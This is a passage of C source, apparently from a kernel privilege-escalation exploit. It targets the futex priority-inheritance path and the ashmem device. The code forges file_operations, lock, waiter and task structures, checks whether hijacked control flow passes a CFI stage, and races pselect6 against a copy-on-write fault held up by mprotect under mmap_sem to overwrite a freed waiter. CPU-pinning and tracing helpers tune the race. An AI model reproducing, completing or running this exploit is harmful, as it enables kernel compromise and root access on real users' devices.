     * stack data. The sanitize does FUTEX_LOCK_PI + FUTEX_UNLOCK_PI
     * which makes remove_waiter() NULL out current->pi_blocked_on. */
    route_pi_sanitize();

    pr_info("overlay pselect ret=%ld attempt=%d page=%016zx "
            "lock=%016zx w0=%016zx task=%016zx fops=%016zx "
            "misc_fops=%016zx\n",
            psel_ret, route_attempt, page_base,
            fake_lock, fake_w0, fake_task, fake_fops,
            (uint64_t)canon_addr(ASHMEM_MISC_FOPS));

    calls = atomic_load(&consumer_calls);
    success = atomic_load(&consumer_success);
    pr_info("route walk attempt=%d/%d calls=%d success=%d walk_us=%d\n",
            route_attempt, PSELECT_CFI_ROUTE_ATTEMPTS, calls, success,
            atomic_load(&consumer_walk_us));
    (void)route_payload_canary("after-fops-walk", NULL);

    int route_signal = calls > 0 && success > 0;
    if (route_signal) {
      __atomic_store_n(&fops_backing_retention_required, 1,
                       __ATOMIC_RELEASE);
    }
    if (route_signal) {
      int probe_fd = open(ashmem_path, O_RDWR | O_CLOEXEC);
      pr_info("fops probe: open fd=%d errno=%d\n", probe_fd, errno);
      if (probe_fd >= 0)
        close(probe_fd);

      if (skip_cfi_stage) {
        route_verified = 1;
        cfi_last_step = 0;
        pr_info("skip_cfi_stage: accepting route as verified\n");
      } else if (try_cfi_stage()) {
        cfi_last_step = 0;
        route_verified = 1;
      } else if (!cfi_last_step) {
        cfi_last_step = 32;
      }
    } else {
      cfi_last_step = 33;
      cfi_last_errno = 0;
    }

    if (route_verified || cfi_dirty_seen ||
        __atomic_load_n(&fops_backing_retention_required, __ATOMIC_ACQUIRE)) {
      break;
    }
    pr_info("pselect cfi miss attempt=%d/%d step=%d errno=%d; "
             "refreshing FOPS page\n",
            route_attempt, PSELECT_CFI_ROUTE_ATTEMPTS, cfi_last_step,
            cfi_last_errno);
  }

  pr_info("pselect route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, cfi_last_step, cfi_last_errno);
}

/* READINESS SPRAY + COW-FAULT BLOCKER
 *
 * pselect6 first copies the write-fd bitmap from a prefaulted MAP_PRIVATE
 * file mapping, computes the readiness result into its on-stack fdsets, then
 * copies the result back to the same mapping. The first copy is a read and
 * succeeds through the existing read-only file PTE. The result copy is a
 * write, so it takes a COW fault.
 *
 * A helper thread holds mm->mmap_sem while mprotect() walks a large set of
 * prefaulted read-only PTEs. The mapping remains a single VMA: unlike the
 * first VMA-forest prototype, this does not churn mm->map_count (which can
 * alias an unreclaimed mm_struct in a missed slab reclaim). The COW fault
 * sleeps while core_sys_select's deep frame is live, so schedule frames grow
 * below the reclaimed waiter. */

extern long readiness_pselect_asm(int nfds, fd_set *readfds,
                                  fd_set *writefds, fd_set *exceptfds);

#define READINESS_PTE_MB_DEFAULT 2048
#define READINESS_PTE_MB_MAX 16384
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
#define READINESS_LOCK_HEADSTART_USEC 50
#else
#define READINESS_LOCK_HEADSTART_USEC 100
#endif

struct readiness_cow_ctx {
  void *region;
  size_t region_len;
  int route_attempt;
  atomic_int start;
  atomic_int entered;
  atomic_int tid;
  atomic_int abort;
  atomic_int release_mprotect;
  atomic_int mprotect_started;
  atomic_int stop_mprotect;
  atomic_int done;
  int ret;
  int err;
  unsigned long iterations;
  long long elapsed_us;
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  atomic_int affinity_ready;
  int affinity_errno;
  int affinity_core;
  int affinity_cpu;
  unsigned long long affinity_mask;
#endif
};

static long long readiness_now_us(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return (long long)ts.tv_sec * 1000000LL + ts.tv_nsec / 1000;
}

#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
#define READINESS_TRACE_CAP 16
#define READINESS_MPROTECT_TRACE_CAP 128
enum readiness_trace_event {
  READINESS_TRACE_MPROTECT_BEFORE = 1,
  READINESS_TRACE_MPROTECT_AFTER,
  READINESS_TRACE_MONITOR_ARMED,
  READINESS_TRACE_MONITOR_FIRST_STATE,
  READINESS_TRACE_MONITOR_BLOCKED,
  READINESS_TRACE_PSELECT_BEFORE,
  READINESS_TRACE_PSELECT_AFTER,
  READINESS_TRACE_COW_ENTERED,
  READINESS_TRACE_TRIGGER_GATE_OPEN,
  READINESS_TRACE_POST_GATE_RUNNABLE,
  READINESS_TRACE_MONITOR_POST_PSELECT,
  READINESS_TRACE_MONITOR_DSTATE_DECISION,
  READINESS_TRACE_MONITOR_PSELECT_GATE_RECHECK,
  READINESS_TRACE_MONITOR_PSELECT_FINAL_RECHECK,
};

struct readiness_trace_entry {
  long long at_us;
  int event;
  int value;
};

static struct readiness_trace_entry readiness_trace[READINESS_TRACE_CAP];
static atomic_int readiness_trace_count;

struct readiness_mprotect_trace_entry {
  long long at_us;
  unsigned long call_index;
  int entering;
  int restore;
  int prot;
  int ret;
  int err;
};

static struct readiness_mprotect_trace_entry
    readiness_mprotect_trace[READINESS_MPROTECT_TRACE_CAP];
static atomic_int readiness_mprotect_trace_count;

static void readiness_trace_reset(void) {
  atomic_store(&readiness_trace_count, 0);
  atomic_store(&readiness_mprotect_trace_count, 0);
}

static void readiness_trace_mark(int event, int value) {
  int slot = atomic_fetch_add(&readiness_trace_count, 1);
  if (slot < READINESS_TRACE_CAP) {
    readiness_trace[slot].at_us = readiness_now_us();
    readiness_trace[slot].event = event;
    readiness_trace[slot].value = value;
  }
}

/* COWTRACE value for monitor-decision events:
 * bits 0-15=poll, 16=trigger gate, 17=runnable after gate,
 * 18=pselect active before recheck, 19=recheck value is valid,
 * 20=pselect active after recheck, 21=monitor stop set after recheck.
 */
static int readiness_trace_monitor_value(unsigned long long polls,
                                         int trigger_gate,
                                         int runnable_after_gate,
                                         int pselect_active_before,
                                         int recheck_valid,
                                         int pselect_active_after,
                                         int monitor_stopped) {
  unsigned int value = (unsigned int)(polls & 0xffffU);
  if (trigger_gate)
    value |= 1U << 16;
  if (runnable_after_gate)
    value |= 1U << 17;
  if (pselect_active_before)
    value |= 1U << 18;
  if (recheck_valid)
    value |= 1U << 19;
  if (recheck_valid && pselect_active_after)
    value |= 1U << 20;
  if (recheck_valid && monitor_stopped)
    value |= 1U << 21;
  return (int)value;
}

static void readiness_trace_flush(int route_attempt) {
  int count = atomic_load(&readiness_trace_count);
  if (count > READINESS_TRACE_CAP)
    count = READINESS_TRACE_CAP;
  for (int i = 0; i < count; i++) {
    struct readiness_trace_entry entry = readiness_trace[i];
    pr_info("COWTRACE attempt=%d event=%d at_us=%lld value=%d\n",
            route_attempt, entry.event, entry.at_us, entry.value);
  }
}

static void readiness_mprotect_trace_mark(long long at_us,
                                           unsigned long call_index,
                                           int entering, int restore,
                                           int prot, int ret, int err) {
  int slot = atomic_fetch_add(&readiness_mprotect_trace_count, 1);
  if (slot < READINESS_MPROTECT_TRACE_CAP) {
    struct readiness_mprotect_trace_entry *entry =
        &readiness_mprotect_trace[slot];
    entry->at_us = at_us;
    entry->call_index = call_index;
    entry->entering = entering;
    entry->restore = restore;
    entry->prot = prot;
    entry->ret = ret;
    entry->err = err;
  }
}

static int readiness_traced_mprotect(void *address, size_t length, int prot,
                                     unsigned long call_index, int restore,
                                     int *err_out) {
  errno = 0;
  long long entered_us = readiness_now_us();
  readiness_mprotect_trace_mark(entered_us, call_index, 1, restore, prot, 0,
                                0);
  int ret = mprotect(address, length, prot);
  int err = ret == 0 ? 0 : errno;
  long long returned_us = readiness_now_us();
  readiness_mprotect_trace_mark(returned_us, call_index, 0, restore, prot,
                                ret, err);
  *err_out = err;
  return ret;
}

static void readiness_mprotect_trace_flush(int route_attempt) {
  int count = atomic_load(&readiness_mprotect_trace_count);
  int truncated = count > READINESS_MPROTECT_TRACE_CAP;
  if (truncated)
    count = READINESS_MPROTECT_TRACE_CAP;
  pr_info("MPTIME attempt=%d events=%d capacity=%d truncated=%d\n",
          route_attempt, count, READINESS_MPROTECT_TRACE_CAP, truncated);
  for (int i = 0; i < count; i++) {
    struct readiness_mprotect_trace_entry entry =
        readiness_mprotect_trace[i];
    pr_info("MPTIME attempt=%d call=%lu phase=%s kind=%s prot=%d ret=%d "
            "errno=%d at_us=%lld\n",
            route_attempt, entry.call_index,
            entry.entering ? "enter" : "return",
            entry.restore ? "restore" : "loop", entry.prot, entry.ret,
            entry.err, entry.at_us);
  }
}

static void readiness_log_cow_pagemap(const char *phase, int ret, int err,
                                      unsigned long long entry) {
  pr_info("readiness COW pagemap phase=%s result=%d errno=%d "
          "entry=%016llx present=%d file=%d exclusive=%d soft_dirty=%d\n",
          phase, ret, err, entry, (int)((entry >> 63) & 1ULL),
          (int)((entry >> 61) & 1ULL), (int)((entry >> 56) & 1ULL),
          (int)((entry >> 55) & 1ULL));
}
#endif

static size_t readiness_pte_mb(void) {
  const char *value = getenv("READINESS_PTE_MB");
  if (!value || !*value)
    return READINESS_PTE_MB_DEFAULT;

  char *end = NULL;
  errno = 0;
  unsigned long mb = strtoul(value, &end, 0);
  if (errno || end == value || *end || mb < 64 || mb > READINESS_PTE_MB_MAX)
    return READINESS_PTE_MB_DEFAULT;
  return (size_t)mb;
}

static int readiness_prepare_pte_region(struct readiness_cow_ctx *ctx) {
  size_t page_size = (size_t)sysconf(_SC_PAGESIZE);
  ctx->region_len = readiness_pte_mb() * 1024UL * 1024UL;
  ctx->region = mmap(NULL, ctx->region_len, PROT_READ,
                     MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
  if (ctx->region == MAP_FAILED) {
    ctx->region = NULL;
    return 0;
  }
#ifdef MADV_NOHUGEPAGE
  (void)madvise(ctx->region, ctx->region_len, MADV_NOHUGEPAGE);
#endif

  /* Read faults map the shared zero page: this installs ordinary PTEs and
   * page tables without allocating region_len bytes of physical memory. */
  unsigned long prefault = 0;
  for (size_t off = 0; off < ctx->region_len; off += page_size)
    prefault += *(volatile unsigned char *)((char *)ctx->region + off);
  __asm__ volatile("" : : "r"(prefault) : "memory");
  return 1;
}

#if (defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE) || \
    RMG_PI_DYNAMIC_ROLE_PLACEMENT
static unsigned long long readiness_affinity_mask64(const cpu_set_t *mask) {
  unsigned long long bits = 0;
  for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
    if (CPU_ISSET(cpu, mask))
      bits |= 1ULL << cpu;
  }
  return bits;
}
#endif

#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && RMG_DIAG_PASSIVE_COW_OBSERVER
static int readiness_diag_read_snapshot_file(const char *path, char *buffer,
                                             size_t capacity,
                                             size_t *length_out) {
  if (!path || !buffer || capacity < 2 || !length_out)
    return EINVAL;
  *length_out = 0;
  buffer[0] = '\0';

  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0)
    return errno ? errno : EIO;

  int read_error = 0;
  while (*length_out < capacity - 1) {
    ssize_t count = read(fd, buffer + *length_out,
                         capacity - 1 - *length_out);
    if (count < 0) {
      if (errno == EINTR)
        continue;
      read_error = errno ? errno : EIO;
      break;
    }
    if (count == 0)
      break;
    *length_out += (size_t)count;
  }
  if (*length_out == capacity - 1 && read_error == 0)
    read_error = EOVERFLOW;
  buffer[*length_out] = '\0';
  close(fd);
  return read_error;
}

static void readiness_diag_log_cgroup_snapshot(const char *phase,
                                               const char *path,
                                               char *buffer,
                                               int read_error) {
  if (read_error && buffer[0] == '\0') {
    pr_info("RMG_COW_MONITOR_CGROUP phase=%s path=%s read_errno=%d\n",
            phase, path, read_error);
    return;
  }

  char *line = buffer;
  while (*line != '\0') {
    char *next = strchr(line, '\n');
    if (next != NULL)
      *next++ = '\0';
    size_t line_len = strlen(line);
    if (line_len > 0 && line[line_len - 1] == '\r')
      line[line_len - 1] = '\0';
    if (*line != '\0')
      pr_info("RMG_COW_MONITOR_CGROUP phase=%s path=%s read_errno=%d "
              "entry=%s\n", phase, path, read_error, line);
    if (next == NULL)
      break;
    line = next;
  }
}

static void readiness_diag_log_allowed_status(const char *phase,
                                              const char *path,
                                              char *buffer,
                                              int read_error) {
  unsigned int fields = 0;
  char *line = buffer;
  while (*line != '\0') {
    char *next = strchr(line, '\n');
    if (next != NULL)
      *next++ = '\0';
    size_t line_len = strlen(line);
    if (line_len > 0 && line[line_len - 1] == '\r')
      line[line_len - 1] = '\0';
    if (strncmp(line, "Cpus_allowed:", 13) == 0 ||
        strncmp(line, "Cpus_allowed_list:", 18) == 0) {
      pr_info("RMG_COW_MONITOR_STATUS phase=%s path=%s read_errno=%d "
              "entry=%s\n", phase, path, read_error, line);
      fields++;
    }
    if (next == NULL)
      break;
    line = next;
  }
  if (fields == 0)
    pr_info("RMG_COW_MONITOR_STATUS phase=%s path=%s read_errno=%d "
            "allowed_fields=missing\n", phase, path, read_error);
}

static int readiness_diag_parse_core_ctl_snapshot(
    char *buffer, unsigned long long *online_mask_out,
    unsigned long long *isolated_mask_out,
    unsigned long long *seen_cpu_out,
    unsigned long long *seen_online_out,
    unsigned long long *seen_isolated_out) {
  unsigned long long seen_cpu = 0;
  unsigned long long seen_online = 0;
  unsigned long long seen_isolated = 0;
  unsigned long long online_mask = 0;
  unsigned long long isolated_mask = 0;
  int current_cpu = -1;
  int parse_error = 0;
  char *line = buffer;
  while (*line != '\0') {
    char *next = strchr(line, '\n');
    if (next != NULL)
      *next++ = '\0';
    while (*line == ' ' || *line == '\t' || *line == '\r')
      line++;

    char extra = '\0';
    int parsed_cpu = -1;
    int parsed_value = -1;
    int parsed = 0;
    if (strncmp(line, "CPU:", 4) == 0) {
      parsed = sscanf(line, "CPU: %d %c", &parsed_cpu, &extra);
      if (parsed != 1 || parsed_cpu < 0 || parsed_cpu >= 64) {
        parse_error = EPROTO;
        break;
      }
      unsigned long long bit = 1ULL << parsed_cpu;
      if (seen_cpu & bit) {
        parse_error = EPROTO;
        break;
      }
      seen_cpu |= bit;
      current_cpu = parsed_cpu;
    } else if (strncmp(line, "Online:", 7) == 0) {
      parsed = sscanf(line, "Online: %d %c", &parsed_value, &extra);
      if (parsed != 1 || current_cpu < 0 ||
          (parsed_value != 0 && parsed_value != 1)) {
        parse_error = EPROTO;
        break;
      }
      unsigned long long bit = 1ULL << current_cpu;
      if (seen_online & bit) {
        parse_error = EPROTO;
        break;
      }
      seen_online |= bit;
      if (parsed_value)
        online_mask |= bit;
    } else if (strncmp(line, "Isolated:", 9) == 0) {
      parsed = sscanf(line, "Isolated: %d %c", &parsed_value, &extra);
      if (parsed != 1 || current_cpu < 0 ||
          (parsed_value != 0 && parsed_value != 1)) {
        parse_error = EPROTO;
        break;
      }
      unsigned long long bit = 1ULL << current_cpu;
      if (seen_isolated & bit) {
        parse_error = EPROTO;
        break;
      }
      seen_isolated |= bit;
      if (parsed_value)
        isolated_mask |= bit;
    }
    if (next == NULL)
      break;
    line = next;
  }

  if (parse_error == 0 &&
      (seen_cpu != 0xffULL || seen_online != 0xffULL ||
       seen_isolated != 0xffULL))
    parse_error = EPROTO;
  *online_mask_out = online_mask;
  *isolated_mask_out = isolated_mask;
  *seen_cpu_out = seen_cpu;
  *seen_online_out = seen_online;
  *seen_isolated_out = seen_isolated;
  return parse_error;
}

static void readiness_diag_log_core_ctl_snapshot(const char *phase,
                                                 char *buffer,
                                                 size_t capacity) {
  static const char path[] =
      "/sys/devices/system/cpu/cpu0/core_ctl/global_state";
  size_t length = 0;
  int read_error = readiness_diag_read_snapshot_file(
      path, buffer, capacity, &length);
  unsigned long long online_mask = 0;
  unsigned long long isolated_mask = 0;
  unsigned long long seen_cpu = 0;
  unsigned long long seen_online = 0;
  unsigned long long seen_isolated = 0;
  int parse_error = length > 0
      ? readiness_diag_parse_core_ctl_snapshot(
            buffer, &online_mask, &isolated_mask, &seen_cpu,
            &seen_online, &seen_isolated)
      : EPROTO;
  pr_info("RMG_COW_MONITOR_CORE_CTL phase=%s read_errno=%d parse_errno=%d "
          "seen_cpu=%016llx seen_online=%016llx seen_isolated=%016llx "
          "online=%016llx isolated=%016llx available=%016llx\n",
          phase, read_error, parse_error, seen_cpu, seen_online,
          seen_isolated, online_mask, isolated_mask,
          online_mask & ~isolated_mask);
}

static void readiness_diag_monitor_placement_snapshot(const char *phase) {
  int saved_errno = errno;
  cpu_set_t affinity;
  CPU_ZERO(&affinity);
  errno = 0;
  int affinity_ret = sched_getaffinity(0, sizeof(affinity), &affinity);
  int affinity_errno = affinity_ret == 0 ? 0 : errno;
  unsigned long long affinity_mask = affinity_ret == 0
      ? readiness_affinity_mask64(&affinity) : 0;
  errno = 0;
  int current_cpu = sched_getcpu();
  int current_cpu_errno = current_cpu >= 0 ? 0 : errno;
  struct timespec now = {0, 0};
  int clock_ret = clock_gettime(CLOCK_MONOTONIC, &now);
  unsigned long long monotonic_us = clock_ret == 0
      ? (unsigned long long)now.tv_sec * 1000000ULL +
            (unsigned long long)now.tv_nsec / 1000ULL
      : 0;
  pid_t tid = (pid_t)syscall(SYS_gettid);
  pr_info("RMG_COW_MONITOR_SNAPSHOT phase=%s tid=%ld mono_us=%llu "
          "affinity=%d/%d mask=%016llx cpu=%d/%d\n",
          phase, (long)tid, monotonic_us, affinity_ret, affinity_errno,
          affinity_mask, current_cpu, current_cpu_errno);

  char path[128];
  char buffer[4096];
  size_t length = 0;
  snprintf(path, sizeof(path), "/proc/self/task/%ld/cgroup", (long)tid);
  int read_error = readiness_diag_read_snapshot_file(
      path, buffer, sizeof(buffer), &length);
  readiness_diag_log_cgroup_snapshot(phase, path, buffer, read_error);

  snprintf(path, sizeof(path), "/proc/self/task/%ld/status", (long)tid);
  read_error = readiness_diag_read_snapshot_file(
      path, buffer, sizeof(buffer), &length);
  readiness_diag_log_allowed_status(phase, path, buffer, read_error);

  readiness_diag_log_core_ctl_snapshot(phase, buffer, sizeof(buffer));
  errno = saved_errno;
}
#endif

#if RMG_PI_DYNAMIC_ROLE_PLACEMENT
static void readiness_log_dynamic_role_file(const char *name,
                                            const char *path) {
  int saved_errno = errno;
  char buffer[384] = {0};
  size_t length = 0;
  int read_errno = 0;
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    read_errno = errno ? errno : EIO;
  } else {
    ssize_t count;
    do {
      count = read(fd, buffer, sizeof(buffer) - 1);
    } while (count < 0 && errno == EINTR);
    if (count < 0) {
      read_errno = errno ? errno : EIO;
    } else {
      length = (size_t)count;
      buffer[length] = '\0';
      for (size_t i = 0; i < length; i++) {
        if (buffer[i] == '\n' || buffer[i] == '\r')
          buffer[i] = ';';
      }
    }
    close(fd);
  }
  pr_info("RMG_PI_DYNAMIC_ROLE_FILE name=%s path=%s read=%d errno=%d "
          "value=%.*s\n",
          name, path, read_errno == 0, read_errno, (int)length, buffer);
  errno = saved_errno;
}

static void readiness_log_dynamic_role_runtime(const cpu_set_t *helper_allowed,
                                               int waiter_core,
                                               int helper_core,
                                               int consumer_core) {
  int saved_errno = errno;
  int consumer_tid = rmg_diag_route_consumer_tid();
  cpu_set_t consumer_mask;
  CPU_ZERO(&consumer_mask);
  errno = 0;
  int consumer_ret = consumer_tid > 0
      ? sched_getaffinity(consumer_tid, sizeof(consumer_mask), &consumer_mask)
      : -1;
  int consumer_errno = consumer_ret == 0 ? 0 :
      consumer_tid > 0 ? (errno ? errno : EIO) : ESRCH;
  int consumer_count = 0;
  if (consumer_ret == 0) {
    for (int cpu = 0; cpu < CPU_SETSIZE; cpu++)
      consumer_count += CPU_ISSET(cpu, &consumer_mask) ? 1 : 0;
  }
  errno = 0;
  int helper_cpu = sched_getcpu();
  int helper_cpu_errno = helper_cpu >= 0 ? 0 : (errno ? errno : EIO);
  int helper_tid = (int)syscall(SYS_gettid);
  pr_info("RMG_PI_DYNAMIC_ROLE_RUNTIME phase=mmap-helper-selection "
          "waiter=%d helper=%d consumer=%d helper_tid=%ld helper_cpu=%d/%d "
          "helper_allowed=%016llx consumer_tid=%d "
          "consumer_affinity=%d/%d consumer_mask=%016llx "
          "consumer_count=%d\n",
          waiter_core, helper_core, consumer_core,
          (long)helper_tid, helper_cpu, helper_cpu_errno,
          readiness_affinity_mask64(helper_allowed), consumer_tid,
          consumer_ret, consumer_errno,
          consumer_ret == 0 ? readiness_affinity_mask64(&consumer_mask) : 0,
          consumer_count);

  char task_cgroup_path[96];
  snprintf(task_cgroup_path, sizeof(task_cgroup_path),
           "/proc/self/task/%d/cgroup", helper_tid);
  readiness_log_dynamic_role_file("helper-cgroup", task_cgroup_path);
  if (consumer_tid > 0) {
    snprintf(task_cgroup_path, sizeof(task_cgroup_path),
             "/proc/self/task/%d/cgroup", consumer_tid);
    readiness_log_dynamic_role_file("consumer-cgroup", task_cgroup_path);
  }
  readiness_log_dynamic_role_file("online-cpus",
                                  "/sys/devices/system/cpu/online");
  readiness_log_dynamic_role_file("isolated-cpus",
                                  "/sys/devices/system/cpu/isolated");
  errno = saved_errno;
}

static int readiness_select_route_helper_core(const cpu_set_t *allowed,
                                              int waiter_core) {
  int preferred = rmg_diag_pi_helper_cpu();
  int consumer = rmg_diag_pi_consumer_cpu();
  readiness_log_dynamic_role_runtime(allowed, waiter_core, preferred,
                                     consumer);
  if (preferred >= 0 && preferred < CPU_SETSIZE &&
      preferred != waiter_core && preferred != consumer &&
      consumer >= 0 && consumer < CPU_SETSIZE &&
      CPU_ISSET(preferred, allowed) && CPU_ISSET(consumer, allowed))
    return preferred;

  if (waiter_core < 0 || waiter_core >= CPU_SETSIZE ||
      !CPU_ISSET(waiter_core, allowed)) {
    pr_warning("RMG_PI_DYNAMIC_ROLE_REFRESH helper-stop=waiter-unavailable "
               "waiter=%d helper=%d consumer=%d allowed=%016llx\n",
               waiter_core, preferred, consumer,
               readiness_affinity_mask64(allowed));
    return -1;
  }

  if (consumer >= 0 && consumer < CPU_SETSIZE &&
      preferred >= 0 && preferred < CPU_SETSIZE &&
      consumer != waiter_core && preferred != waiter_core &&
      preferred != consumer && CPU_ISSET(consumer, allowed) &&
      CPU_ISSET(preferred, allowed)) {
    return preferred;
  }

  /* The effective mask can change during the controlled reclaim between
   * readiness attempts. Refresh the pair together: retaining a consumer CPU
   * that just left the mask makes a still-usable helper look unavailable.
   * The consumer thread may already be stopped by the COW route; this tuple
   * only reserves distinct CPUs for the current helper placement. */
  static const int role_pairs[][2] = {
      {RMG_PI_ROUTE_HELPER_CPU, RMG_PI_ROUTE_CONSUMER_CPU},
      {4, 6}, {5, 6}, {4, 5}, {6, 5}, {5, 4}, {6, 4},
  };
  for (size_t i = 0; i < sizeof(role_pairs) / sizeof(role_pairs[0]); i++) {
    int candidate_helper = role_pairs[i][0];
    int candidate_consumer = role_pairs[i][1];
    if (candidate_helper < 0 || candidate_helper >= CPU_SETSIZE ||
        candidate_consumer < 0 || candidate_consumer >= CPU_SETSIZE ||
        candidate_helper == waiter_core ||
        candidate_consumer == waiter_core ||
        candidate_helper == candidate_consumer ||
        !CPU_ISSET(candidate_helper, allowed) ||
        !CPU_ISSET(candidate_consumer, allowed))
      continue;
    __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu, candidate_helper,
                     __ATOMIC_RELEASE);
    __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu, candidate_consumer,
                     __ATOMIC_RELEASE);
    pr_info("RMG_PI_DYNAMIC_ROLE_REFRESH phase=helper-live-mask "
            "old_helper=%d old_consumer=%d helper=%d consumer=%d "
            "allowed=%016llx\n",
            preferred, consumer, candidate_helper, candidate_consumer,
            readiness_affinity_mask64(allowed));
    return candidate_helper;
  }

  pr_warning("RMG_PI_DYNAMIC_ROLE_REFRESH helper-stop=no-distinct-pair "
             "waiter=%d helper=%d consumer=%d allowed=%016llx\n",
             waiter_core, preferred, consumer,
             readiness_affinity_mask64(allowed));
  return -1;
}
#endif

#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && RMG_DIAG_PASSIVE_COW_OBSERVER
static int readiness_select_passive_helper_core(const cpu_set_t *allowed,
                                                int waiter_core) {
  int published_consumer_core = -1;
#if RMG_DIAG_COW_DYNAMIC_CONSUMER_ROLE
  published_consumer_core = atomic_load_explicit(&route_consumer_role_cpu,
                                                  memory_order_acquire);
#endif
#if RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER
  int selected = __atomic_load_n(&rmg_diag_pi_selected_passive_helper_cpu,
                                  __ATOMIC_ACQUIRE);
  int consumer_core = rmg_diag_pi_consumer_cpu();
  if (published_consumer_core >= 0)
    consumer_core = published_consumer_core;
  int observer_core = RMG_DIAG_COW_OBSERVER_CPU;
  if (selected >= 0 && selected < CPU_SETSIZE &&
      selected != waiter_core && selected != consumer_core &&
      selected != observer_core && CPU_ISSET(selected, allowed)) {
    pr_info("RMG_COW_DYNAMIC_ROLE_REFRESH phase=passive_observer "
            "selected=%d waiter=%d consumer=%d observer=%d "
            "allowed=%016llx source=pre-cmp-pair\n",
            selected, waiter_core, consumer_core, observer_core,
            readiness_affinity_mask64(allowed));
    return selected;
  }

  static const int helper_candidates[] = {
      RMG_DIAG_PASSIVE_COW_HELPER_CORE, 6, 5, 4};
  for (size_t i = 0;
       i < sizeof(helper_candidates) / sizeof(helper_candidates[0]); i++) {
    int candidate = helper_candidates[i];
    if (candidate < 0 || candidate >= CPU_SETSIZE ||
        candidate == waiter_core || candidate == consumer_core ||
        candidate == observer_core || !CPU_ISSET(candidate, allowed))
      continue;

    __atomic_store_n(&rmg_diag_pi_selected_passive_helper_cpu, candidate,
                     __ATOMIC_RELEASE);
    pr_info("RMG_COW_DYNAMIC_ROLE_REFRESH phase=passive_observer "
            "old_helper=%d helper=%d waiter=%d consumer=%d observer=%d "
            "allowed=%016llx source=monitor-live-mask\n",
            selected, candidate, waiter_core, consumer_core, observer_core,
            readiness_affinity_mask64(allowed));
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    readiness_checkpoint_preserve_errno(
        "readiness-observer-helper-refresh",
        (unsigned long long)(long long)selected, candidate);
#endif
    return candidate;
  }

  pr_warning("RMG_COW_DYNAMIC_ROLE_REFRESH passive-helper-invalid=1 "
             "selected=%d waiter=%d consumer=%d observer=%d "
             "allowed=%016llx stop=1\n",
             selected, waiter_core, consumer_core, observer_core,
             readiness_affinity_mask64(allowed));
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno(
      "readiness-observer-helper-invalid",
      (unsigned long long)(long long)selected,
      readiness_affinity_mask64(allowed));
#endif
  return -1;
#endif
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
#if defined(RMG_DIAG_PASSIVE_COW_HELPER_CORE) && \
    RMG_DIAG_PASSIVE_COW_HELPER_CORE >= 0
  int passive_core = RMG_DIAG_PASSIVE_COW_HELPER_CORE;
  int consumer_core = rmg_diag_pi_consumer_cpu();
  if (published_consumer_core >= 0)
    consumer_core = published_consumer_core;
  if (passive_core < CPU_SETSIZE && passive_core != waiter_core &&
      passive_core != consumer_core &&
      passive_core != RMG_DIAG_COW_OBSERVER_CPU &&
      CPU_ISSET(passive_core, allowed))
    return passive_core;
#endif
  int preferred = rmg_diag_pi_helper_cpu();
  if (preferred >= 0 && preferred < CPU_SETSIZE &&
      preferred != waiter_core && CPU_ISSET(preferred, allowed))
    return preferred;
#if RMG_DIAG_DYNAMIC_BIG_ROLES
  int consumer = rmg_diag_pi_consumer_cpu();
  if (consumer >= 0 && consumer < CPU_SETSIZE &&
      CPU_ISSET(consumer, allowed)) {
    static const int helper_candidates[] = {4, 5, 6};
    for (size_t i = 0;
         i < sizeof(helper_candidates) / sizeof(helper_candidates[0]); i++) {
      int candidate = helper_candidates[i];
      if (candidate >= CPU_SETSIZE || candidate == waiter_core ||
          candidate == consumer || candidate == RMG_DIAG_COW_OBSERVER_CPU ||
          !CPU_ISSET(candidate, allowed))
        continue;
      __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu, candidate,
                       __ATOMIC_RELEASE);
      pr_info("RMG_COW_DYNAMIC_ROLE_REFRESH phase=passive_observer "
              "old_helper=%d helper=%d consumer=%d allowed=%016llx\n",
              preferred, candidate, consumer,
              readiness_affinity_mask64(allowed));
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      readiness_checkpoint_preserve_errno(
          "readiness-observer-helper-refresh", preferred, candidate);
#endif
      return candidate;
    }
  }
#endif
  return -1;
#else
#if defined(RMG_DIAG_PASSIVE_COW_HELPER_CORE) && \
    RMG_DIAG_PASSIVE_COW_HELPER_CORE >= 0
  int preferred = RMG_DIAG_PASSIVE_COW_HELPER_CORE;
  if (preferred < CPU_SETSIZE && preferred != waiter_core &&
      preferred != published_consumer_core &&
      CPU_ISSET(preferred, allowed))
    return preferred;
#endif
  for (int cpu = CPU_SETSIZE - 1; cpu >= 0; cpu--) {
    if (cpu != waiter_core && cpu != published_consumer_core &&
        CPU_ISSET(cpu, allowed))
      return cpu;
  }
  return -1;
#endif
}

static int readiness_pin_passive_observer(
    int waiter_core, int *observer_core, int *helper_core,
    unsigned long long *inherited_bits, unsigned long long *allowed_bits,
    unsigned long long *effective_bits) {
  cpu_set_t inherited, all_cpus, allowed, requested, effective;
  CPU_ZERO(&inherited);
  memset(&all_cpus, 0xff, sizeof(all_cpus));
  CPU_ZERO(&allowed);
  CPU_ZERO(&requested);
  CPU_ZERO(&effective);
  *observer_core = -1;
  *helper_core = -1;
  *inherited_bits = 0;
  *allowed_bits = 0;
  *effective_bits = 0;

  if (waiter_core < 0) {
    errno = EINVAL;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    readiness_checkpoint_preserve_errno(
        "readiness-observer-invalid-waiter", waiter_core, EINVAL);
#endif
    return -1;
  }

